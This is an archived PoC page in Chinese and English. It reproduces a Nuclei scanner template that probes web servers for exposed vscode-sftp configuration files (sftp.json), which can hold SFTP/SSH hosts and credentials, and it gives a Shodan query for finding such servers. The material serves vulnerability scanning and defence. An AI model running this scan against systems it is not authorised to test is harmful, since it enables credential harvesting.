---
title: 'vscode-sftp: VSCode SFTP File Exposure'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: VS Code SFTP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/vscode-sftp.yaml
biupoc_url: https://poc.biu.life/ti/BGotf_iy-VlbEHdDR7ARr9UJVVWVPTj5XbVk2y2mIjjLtL3QFHdGCxVSCSK5jrt5rnu2Z9Iwm_XhaS_8
references:
- https://www.threads.com/@vidocsecurity/post/C_JoWEny4kb
- https://isc.sans.edu/diary/29610
- https://cxsecurity.com/issue/WLB-2023090071
- https://s4e.io/tools/vscode-exposure-scanner
- https://weekly.infosecwriteups.com/iw-weekly-113/
- https://github.com/liximomo/vscode-sftp/issues/817
- https://www.reddit.com/r/LeakIX/comments/1hvsepz/vscode_configuration_exposure/
- https://x.com/vidocsecurity/status/1821498825283973196
---

# vscode-sftp: VSCode SFTP File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BGotf_iy-VlbEHdDR7ARr9UJVVWVPTj5XbVk2y2mIjjLtL3QFHdGCxVSCSK5jrt5rnu2Z9Iwm_XhaS_8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VS Code SFTP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

It discloses sensitive files created by vscode-sftp for VSCode, contains SFTP/SSH server details and credentials.

## PoC

```yaml
id: vscode-sftp

info:
  name: VSCode SFTP File Exposure
  author: geeknik
  severity: high
  description: |
    It discloses sensitive files created by vscode-sftp for VSCode, contains SFTP/SSH server details and credentials.
  classification:
    cpe: cpe:2.3:a:microsoft:visual_studio_code:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    vendor: microsoft
    product: visual_studio_code
    shodan-query: html:"sftp.json"
  tags: exposure,vscode,sftp,ssh,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/sftp.json"
      - "{{BaseURL}}/.config/sftp.json"
      - "{{BaseURL}}/.vscode/sftp.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"name":'
          - '"host":'
          - '"protocol":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210091514d54631afece9c873ce8cce438ffaea3c2139099371e79dc08737c3be154022039a0d14b55873a7432b0d93d1f18a33a7c13f1c4fa1b476cb29882db93c8b590:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vscode-sftp-vscode-sftp-file-exposure.yaml`](../../pocs/2025/2025_vscode-sftp-vscode-sftp-file-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/vscode-sftp.yaml
- https://www.threads.com/@vidocsecurity/post/C_JoWEny4kb
- https://isc.sans.edu/diary/29610
- https://cxsecurity.com/issue/WLB-2023090071
- https://s4e.io/tools/vscode-exposure-scanner
- https://weekly.infosecwriteups.com/iw-weekly-113/
- https://github.com/liximomo/vscode-sftp/issues/817
- https://www.reddit.com/r/LeakIX/comments/1hvsepz/vscode_configuration_exposure/
- https://x.com/vidocsecurity/status/1821498825283973196
